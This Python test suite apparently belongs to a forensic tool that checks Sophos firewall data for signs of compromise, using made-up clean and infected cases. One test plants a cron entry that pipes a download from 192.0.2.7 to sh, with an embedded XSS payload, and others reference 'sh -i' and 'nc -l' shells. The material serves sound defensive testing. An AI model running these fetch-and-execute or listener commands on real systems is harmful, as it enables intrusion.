"""The checks on made-up cases: a normal firewall stays quiet, and every rule fires on its trace."""
import glob
import os
import re
import unittest

import fakefw
import helpers as H
from xfa import kb
from xfa import parsers as P
from xfa import triage
from xfa.iocs import IOCSet


def all_rules():
    """Every rule id in the source, apart from those that need a comparison (test_compare)."""
    text = ""
    for p in glob.glob(os.path.join(H.ROOT, "xfa", "*.py")):
        with open(p, encoding="utf-8") as fh:
            text += fh.read()
    return set(re.findall(r'f\.add\("([A-Z0-9-]+)"', text)) | {r.id for r in kb.COMMANDS}


class CaseTests(H.TempCase):
    def case(self, name, sections, *args, **kw):
        return H.analyze(H.write_case(os.path.join(self.tmp, name), sections, **kw), *args)

    def test_normal_firewall_is_quiet(self):
        res, _ = self.case("clean", H.clean())
        self.assertEqual([(f["rule"], f["title"]) for f in res["findings"] if f["severity"] != "LOW"], [])
        self.assertEqual(H.rules_of(res), {"SSH-KEYS"})
        self.assertEqual(res["errors"], [])
        self.assertEqual([c for c in res["coverage"] if c["status"] in ("missing", "partial")], [])
        self.assertEqual(res["device"]["firmware"], "SFOS 23.0.1 MR-1-Build612")
        self.assertEqual(res["device"]["last_start"], "2025-12-15T08:00:00Z")

    def test_zero_bytes_hide_nothing(self):
        """A shell ignores them, so a script or a list with a few of them still works."""
        found = {}
        for name, change in (("without", str), ("with", lambda t: t.replace("\n", "\0\n\0").replace("e", "e\0"))):
            s = {k: change(v if isinstance(v, str) else "\n".join(v) + "\n") for k, v in H.infected().items()}
            res, _ = self.case("zero_" + name, s, extra=H.INFECTED_EXTRA, session={"prompt": "", "status": "complete"})
            found[name] = {(f["rule"], f["subject"]) for f in res["findings"]}
        self.assertEqual(found["with"], found["without"])

    def test_every_rule_fires(self):
        res, rc = self.case("bad", H.infected(), "--fail-on", "HIGH", extra=H.INFECTED_EXTRA, session={"prompt": "", "status": "complete"})
        self.assertEqual(res["errors"], [])
        self.assertEqual(rc, 3)
        self.assertEqual(all_rules() - H.rules_of(res), set())
        sev = {}
        for f in res["findings"]:
            sev.setdefault(f["rule"], set()).add(f["severity"])
        self.assertIn("CRITICAL", sev["PROC-IOC"])
        self.assertEqual(sev["LIB-IOC"], {"HIGH"})          # a name on the watch list is no proof
        self.assertEqual(sev["PROC-REPLACED"], {"LOW"})     # normal after an update
        self.assertEqual(sev["CMD-LOGS"], {"MEDIUM"})
        self.assertIn("COMPROMISED", res["verdict"].upper())
        # each trace is reported with the thing it is about
        self.assertIn("Hidden process 666: ghost", H.titles(res, "PROC-HIDDEN"))
        self.assertIn("Shell connected to the network: sh -i", H.titles(res, "NET-SHELL"))
        self.assertEqual(H.titles(res, "NET-NOOWNER"), ["TCP port 6667 is open but no process owns it"])
        self.assertIn("Known-bad file: /proc/801/exe", H.titles(res, "FILE-IOC"))
        self.assertIn("Another account has full control: support", H.titles(res, "ACC-ROOT"))
        self.assertEqual(H.titles(res, "KMOD-HIDDEN"), ["Hidden kernel module: ghostmod"])
        self.assertEqual(H.titles(res, "PROC-PS"), ["ps does not show process 810: unlisted"])

    def test_every_finding_points_at_a_line(self):
        folder = H.write_case(os.path.join(self.tmp, "lines"), H.infected(), extra=H.INFECTED_EXTRA)
        res, _ = H.analyze(folder)
        for f in res["findings"]:
            if f["rule"] == "VULN":
                continue
            self.assertTrue(f["evidence"], f["title"])
            for e in f["evidence"]:
                with open(os.path.join(folder, e["file"]), encoding="utf-8") as fh:
                    n = len(fh.read().split("\n"))
                self.assertLessEqual(e.get("line", 0), n, f["title"])

    def test_reports_are_written_and_safe(self):
        s = H.infected()
        s["persist/cron"].append("*/5 * * * * curl -s http://192.0.2.7/<script>alert(1)</script> | sh")
        folder = H.write_case(os.path.join(self.tmp, "html"), s, extra=H.INFECTED_EXTRA)
        H.analyze(folder)
        with open(folder + "_out/report.html", encoding="utf-8") as fh:
            html = fh.read()
        self.assertNotIn("<script>alert", html)
        self.assertIn("&lt;script&gt;alert", html)
        self.assertNotRegex(html, r"""(?i)(src|href)\s*=\s*["']?(https?:)?//""")      # nothing is loaded from elsewhere
        for name in ("findings.txt", "timeline.csv", "observables.csv", "state.json", "SHA256SUMS"):
            self.assertGreater(os.path.getsize(os.path.join(folder + "_out", name)), 0, name)
        with open(folder + "_out/timeline.csv", encoding="utf-8") as fh:
            self.assertIn("SSH login", fh.read())

    def test_missing_and_damaged_parts_are_reported(self):
        s = H.clean()
        del s["boot/config"]            # the start menu names the version as well
        for k in ("proc/processes", "files/list", "sophos/showfw"):
            del s[k]
        rows = "section\tbytes\texit_code\ttransfer\nproc/fds.txt\t10\t0\tDAMAGED\nlogs/x.log\t10\t\tincomplete\n"
        res, _ = self.case("gaps", s, extra={"collected/sections.tsv": rows}, session={"prompt": "", "status": "connection lost: x"})
        notes = {c["area"]: (c["status"], c["detail"]) for c in res["coverage"]}
        self.assertEqual(notes["processes"][0], "missing")
        self.assertEqual(notes["file list"][0], "missing")
        self.assertEqual(notes["system files"][0], "missing")
        self.assertRegex(res["verdict"], "^NOT FINISHED: the collection ended early: connection lost: x")
        self.assertEqual([f["title"] for f in res["findings"] if f["severity"] in ("CRITICAL", "HIGH")], [])     # no alarm because something is missing
        whole, _ = self.case("gaps_whole", s, session={"prompt": "", "status": "complete"})
        self.assertRegex(whole["verdict"], "ONLY PARTLY EXAMINED|Only part of the firewall")
        for name in ("gaps", "gaps_whole"):
            with open(os.path.join(self.tmp, name + "_out", "report.html"), encoding="utf-8") as fh:
                self.assertRegex(fh.read(), "class='verdict v-(MEDIUM|HIGH|CRITICAL)'", name)       # not green
        self.assertEqual(notes["missing security fixes"][0], "missing")
        self.assertIn("proc/fds.txt", notes["collected sections"][1])
        self.assertIn("connection lost", notes["collection"][1])

    def test_helpers_of_sophos_own_sensor(self):
        s = H.clean()
        new = [(860, 1, "/bin/sophoslinuxsensor"), (861, 860, "/memfd:/sophos-subprocess-860-exec1 (deleted)"),
               (862, 861, "/memfd:/sophos-subprocess-860-exec2 (deleted)"),
               (863, 1, "/memfd:/sophos-subprocess-860-exec3 (deleted)"),           # only the name fits
               (864, 720, "/memfd:/sophos-subprocess-720-exec1 (deleted)"),         # started by another program
               (865, 860, "/memfd:/other (deleted)")]
        s["proc/processes"] += [H.proc(pid, ppid, exe, "x%d" % pid, "x%d" % pid) for pid, ppid, exe in new]
        for sec in ("proc/ps_before", "proc/ps_after"):
            s[sec] = list(s[sec]) + ["%5d root 1 S x" % pid for pid, _, _ in new]
        s["proc/ld_env"] = ["720\tLD_PRELOAD=/lib/in_container.so", "730\tLD_PRELOAD=/lib/in_container.so"]
        res, folder = self.case("sensor", s)
        got = {f["subject"][7:]: f["severity"] for f in res["findings"] if f["rule"] == "PROC-MEMFD"}
        self.assertEqual(got, {"/sophos-subprocess-860-exec1": "LOW", "/sophos-subprocess-860-exec2": "LOW", "/sophos-subprocess-860-exec3": "HIGH",
                               "/sophos-subprocess-720-exec1": "HIGH", "/other": "HIGH"})
        wanted = [p for p, _ in triage.choose(os.path.join(self.tmp, "sensor"), IOCSet())]
        self.assertEqual([p for p in wanted if "in_container" in p], ["/proc/720/root/lib/in_container.so"])

    def test_messages_in_an_ordinary_file(self):
        """udevd starts before /dev/kmsg exists and so creates an ordinary file. Anything else in it stays suspicious."""
        index = "file\tpath_on_firewall\treason\tsize\tmode\tuid\tmtime\thash_on_firewall\tsha256_of_copy\tstate\n001_dev_kmsg\t/dev/kmsg\tx\t9\t600\t0\t1\t\t\tcomplete\n"
        log = "<31>udevd[71]: seq 12 queued, 'add' 'module'\n<30>made-up: started\n"
        s = H.clean()
        s["files/odd_names"] = ["/dev/kmsg"]
        for name, copy, want in (("log", log + "<31>ud", "LOW"), ("other", log + "made-up data\n" + log, "MEDIUM"), ("empty", "", "MEDIUM")):
            res, _ = self.case("kmsg_" + name, s, extra={"pulled/index.tsv": index, "pulled/001_dev_kmsg": copy})
            self.assertEqual([f["severity"] for f in res["findings"] if f["rule"] == "FILE-DEV"], [want], name)

    def test_start_programs_and_version_of_a_disk_copy(self):
        """The disk of a firewall whose system files cannot be read: the start menu names the firmware."""
        s = {k: v for k, v in H.clean().items() if k.startswith(("boot/", "files/"))}
        s["boot/config"] = ["==> /boot/grub/grub.cfg <==", "set default=1", 'menuentry "SFLoader" {', "linux /SFLoader quiet", "}", 'menuentry "21_5_1_261" {', "linux /21_5_1_261", "}"]
        s["files/list"] += [H.f_line("/efi/EFI/iPXE/BOOTX64.EFI")]
        s["files/sha256"] += ["e" * 64 + "  /efi/EFI/iPXE/BOOTX64.EFI"]
        info = {"mode": "disk"}

        def boot(res):
            return {(f["rule"], f["severity"], f["subject"]) for f in res["findings"] if f["rule"].startswith("BOOT-")}
        res, _ = self.case("boot", s, info=info, session={"prompt": ""})
        self.assertEqual(res["device"]["firmware"], "SFOS 21.5.1 MR-1-Build261")
        self.assertIn("VULN", H.rules_of(res))
        self.assertEqual(res["inventory"]["start menu"], ["SFLoader: /SFLoader", "21_5_1_261: /21_5_1_261 (starts by itself)"])
        self.assertEqual(boot(res), {("BOOT-UNUSED", "INFO", "/efi/EFI/iPXE/BOOTX64.EFI")})
        lines = res["inventory"]["start programs (EFI)"]
        self.assertEqual([x.split(": ")[1].split("; ")[0] for x in lines], ["GRUB, the same as its own copy in /boot"] * 2 + ["started by nothing on this disk"])
        # a boot entry of the machine starts it: nothing to report
        path = "\\EFI\\iPXE\\BOOTX64.EFI\0".encode("utf-16-le")
        device = b"\4\4" + (len(path) + 4).to_bytes(2, "little") + path + b"\x7f\xff\4\0"
        option = b"\7\0\0\0" + b"\1\0\0\0" + len(device).to_bytes(2, "little") + "iPXE\0".encode("utf-16-le") + device
        t = dict(s, **{"boot/efi": s["boot/efi"] + ["var Boot0002-8be4df61-93ca-11d2-aa0d-00e098032b8c " + option.hex()]})
        res, _ = self.case("boot_entry", t, info=info, session={"prompt": ""})
        self.assertEqual(boot(res), set())
        self.assertIn("started by boot entry Boot0002 iPXE", " ".join(res["inventory"]["start programs (EFI)"]))
        # one replaced alone, one written later than the others
        t = dict(s, **{"files/sha256": [("d" * 64 + x[64:]) if x.endswith("/EFI/BOOT/BOOTX64.EFI") else x for x in s["files/sha256"]],
                       "files/list": s["files/list"][:-1] + [H.f_line("/efi/EFI/iPXE/BOOTX64.EFI", mtime=H.NEW)]})
        res, _ = self.case("boot_replaced", t, info=info, session={"prompt": ""})
        self.assertEqual(boot(res), {("BOOT-EFI", "MEDIUM", "/efi/EFI/BOOT/BOOTX64.EFI"), ("BOOT-UNUSED", "LOW", "/efi/EFI/iPXE/BOOTX64.EFI")})

    def test_earlier_installation(self):
        """What is left of the system from before a reinstallation is checked too, and the report keeps the two apart."""
        s = H.clean()
        s["files/list"] += [H.f_line("/sda_unlisted1/upper/etc/passwd", "644"), H.f_line("/sda_unlisted1/upper/scripts/system/check.sh", mtime=H.NEW),
                            H.f_line("/sda_unlisted1/upper/lib/old.so", kind="character special file"), H.f_line("/sda_unlisted3/newdb/global/.post_MI")]
        s["access/ssh_keys"] += ["==> /sda_unlisted1/upper/root/.ssh/authorized_keys <==", H.KEY.replace("BBBB", "CCCC") + " old@example"]
        at = "systems/sda_unlisted1/"
        extra = {"disk/leftovers.tsv": H.LEFTOVERS,
                 at + "access/accounts.txt": "==> /etc/passwd <==\nroot:x:0:0:root:/root:/bin/sh\nhelper:x:0:0::/root:/bin/sh\n",
                 at + "access/ssh_keys.txt": "==> /root/.ssh/authorized_keys <==\n" + H.KEY.replace("BBBB", "CCCC") + " old@example\n",
                 at + "persist/init.txt": "==> /etc/rc.local <==\n/var/tmp/.x/start &\n"}
        res, _ = self.case("earlier", s, extra=extra)
        self.assertEqual(res["errors"], [])
        old = {f["rule"]: f for f in res["findings"] if f["title"].startswith("Earlier installation (sda_unlisted1): ")}
        self.assertEqual({k: v["severity"] for k, v in old.items()}, {"ACC-ROOT": "HIGH", "SSH-KEYS": "LOW", "PERSIST-TEMP": "MEDIUM", "SYS-CHANGED": "LOW"})
        self.assertEqual((old["ACC-ROOT"]["evidence"][0]["file"], old["ACC-ROOT"]["evidence"][0]["line"]), (at + "access/accounts.txt", 3))
        self.assertIn("last written 2025-04-20", old["ACC-ROOT"]["detail"])
        self.assertIn("/upper/scripts/system/check.sh", old["SYS-CHANGED"]["evidence"][0]["text"])
        about = "\n".join(res["inventory"]["Earlier installation (sda_unlisted1)"])
        for text in ("holds only what differs from its firmware image: 3 files", "helper (uid 0", "scheduled jobs: none changed", "start scripts: none changed", "  /lib/old.so"):
            self.assertIn(text, about)
        # the system in use: its own key only, and a known-bad name is found under the folder it had
        now = {f["rule"]: f for f in res["findings"] if not f["title"].startswith("Earlier")}
        self.assertEqual(set(now), {"SSH-KEYS", "FILE-NAME-IOC"})
        self.assertNotIn("old@example", str(now["SSH-KEYS"]))
        self.assertEqual(now["FILE-NAME-IOC"]["subject"], "/sda_unlisted3/newdb/global/.post_MI")
        # nothing changed there: said plainly
        del extra[at + "access/ssh_keys.txt"], extra[at + "persist/init.txt"]
        extra[at + "access/accounts.txt"] = ""
        s["files/list"][-4:] = []
        res, _ = self.case("earlier_unchanged", s, extra=extra)
        about = "\n".join(res["inventory"]["Earlier installation (sda_unlisted1)"])
        for text in ("as in the firmware image, /etc/passwd was not changed", "SSH keys: none", "programs: none changed"):
            self.assertIn(text, about)
        self.assertEqual([f["title"] for f in res["findings"] if f["title"].startswith("Earlier")], [])

    def test_missing_hashes_are_reported(self):
        s = H.clean()
        s["files/sha256"] = ["sha256sum not found"]
        res, _ = self.case("nohash", s, extra={"collected/sections.tsv": "section\tbytes\texit_code\ttransfer\nproc/fds.txt\t10\t0\tnot hashed\n"})
        notes = {c["area"]: c["status"] for c in res["coverage"]}
        self.assertEqual((notes["file hashes"], notes["transfer check"]), ("missing", "partial"))

    def test_garbage_does_not_stop_the_analysis(self):
        s = {k: "\x00\xff|||\t\t\t\n==> <==\n==> x <==\n--- \n" * 50 for k in H.clean()}
        s["net/proc_net"] = "==> /proc/net/tcp <==\n 0: zz:zz zz 1\n 0: 1:1 2:2 0A a b c d e f g\n==> /proc/net/packet <==\n1 2 3\n"
        s["files/list"] = "x|y|z|a|b|c|d|/p\n755|0|0|99999999999999999999|99999999999999999999|1|regular file|/bin/x\n"
        res, _ = self.case("garbage", s)
        self.assertEqual(res["errors"], [])

    def test_disk_mode_ignores_the_sticks_own_system(self):
        s = H.clean()
        for k in list(s):
            if k.startswith(("proc/", "net/proc_net", "net/netstat", "kernel/modules", "kernel/sys", "sophos/db", "sophos/s")):
                del s[k]
        s["device/identity"] = ["==> /etc/version <==", "SFOS 23.0.1 MR-1-Build612"]
        res, _ = self.case("disk", s, info={"mode": "disk", "acquired_utc": "2025-12-20T10:00:00Z"}, session={},
                           extra={"firmware/bios_region.bin": fakefw.firmware()})
        self.assertNotIn("last_start", res["device"])
        self.assertNotIn("kernel", res["device"])
        self.assertEqual(res["meta"]["acquired_utc"], "2025-12-20T10:00:00Z")
        self.assertEqual(len(res["inventory"]["UEFI firmware volumes"]), 2)
        self.assertEqual([c for c in res["coverage"] if c["status"] == "missing"], [])
        self.assertEqual(H.rules_of(res, "MEDIUM"), set())

    def test_busybox_services_are_no_shells(self):
        p = P.processes("\n".join([H.proc(5, 1, "/bin/busybox", "udhcpc", "udhcpc -i eth0"), H.proc(6, 1, "/bin/busybox", "sh", "-sh"),
                                   H.proc(7, 1, "/bin/busybox", "busybox", "busybox nc -l"), H.proc(8, 1, "/bin/busybox", "part.sh", "/bin/sh /x/part.sh")]))
        from xfa.checks import interpreter, tool
        self.assertEqual([tool(p[i]) for i in (5, 6, 7, 8)], ["udhcpc", "sh", "nc", "sh"])
        self.assertEqual([interpreter(p[i]) for i in (5, 6, 7, 8)], [False, True, True, True])


class KnowledgeTests(unittest.TestCase):
    def test_versions(self):
        for text, want in (("SFOS 21.5.1 MR-1-Build261", (21, 5, 1, "261")), ("XGS2100_RL01_SFOS 21.0.0 GA-Build169# ", (21, 0, 0, "169")),
                           ("SFOS 22.0 GA", (22, 0, 0, "")), ("SFOS 20.0.3 MR-3", (20, 0, 3, ""))):
            v = P.find_version(text)
            self.assertEqual((v.major, v.minor, v.mr, v.build), want, text)
        for text in ("xSFOS 21.0", "version 21.0.0", ""):
            self.assertIsNone(P.find_version(text))

    def test_fixed_vulnerabilities(self):
        def ids(v, hotfix=None):
            return {x.ids.split(",")[0] for x in kb.affected(v, hotfix)}
        self.assertIn("CVE-2022-1040", ids((18, 5, 3)))
        self.assertNotIn("CVE-2022-1040", ids((18, 5, 4)))
        self.assertIn("CVE-2022-3236", ids((19, 0, 1)))
        self.assertNotIn("CVE-2022-3236", ids((19, 0, 2)))
        self.assertIn("CVE-2024-12727", ids((21, 0, 0), 300))
        self.assertNotIn("CVE-2024-12727", ids((21, 0, 0), 320))
        self.assertNotIn("CVE-2025-6704", ids((21, 0, 2)))
        self.assertIn("CVE-2025-6704", ids((21, 5, 0)))
        self.assertEqual(ids((23, 0, 1)), set())

    def test_harmless_commands(self):
        for line in ("curl -s https://update.example/x -o /var/x", "echo x | grep sh", "wget -q http://x/y -O /tmp/list.txt", "nc -z 192.168.1.1 443",
                     "tar cz /log | base64", "rm -f /tmp/x", "cat /dev/tcp", "python3 /scripts/socket_check.py", "exec >/dev/null 2>&1", "cat /log/x.log > /dev/null",
                     "/bin/sh /scripts/a.sh | tee /log/a.log", "mkfifo /tmp/queue", "openssl enc -d -in x | tar x"):
            self.assertEqual([r.id for r in kb.commands(line)], [], line)

    def test_addresses(self):
        self.assertEqual(P.hex_ip("0A01A8C0"), "192.168.1.10")
        self.assertEqual(P.hex_ip("00000000000000000000000001000000"), "::1")
        self.assertEqual(P.hex_ip("0000000000000000FFFF00000A01A8C0"), "192.168.1.10")

    def test_firmware_volumes(self):
        a, b = P.firmware_volumes(fakefw.firmware()), P.firmware_volumes(fakefw.firmware(b"changed"))
        self.assertEqual([(v["offset"], v["size"], v["variables"]) for v in a], [(0, 0x20000, True), (0x40000, 0x40000, False)])
        self.assertEqual(a[0]["sha256"], b[0]["sha256"])
        self.assertNotEqual(a[1]["sha256"], b[1]["sha256"])

    def test_uefi_boot_entry(self):
        name = "Firewall".encode("utf-16-le") + b"\0\0"
        path = "\\EFI\\BOOT\\X.EFI".encode("utf-16-le") + b"\0\0"
        node = b"\x04\x04" + (len(path) + 4).to_bytes(2, "little") + path + b"\x7f\xff\x04\x00"
        o = P.efi_load_option(b"\x07\0\0\0" + b"\x01\0\0\0" + len(node).to_bytes(2, "little") + name + node)
        self.assertEqual(o, {"active": "yes", "description": "Firewall", "path": "\\EFI\\BOOT\\X.EFI"})


if __name__ == "__main__":
    unittest.main()
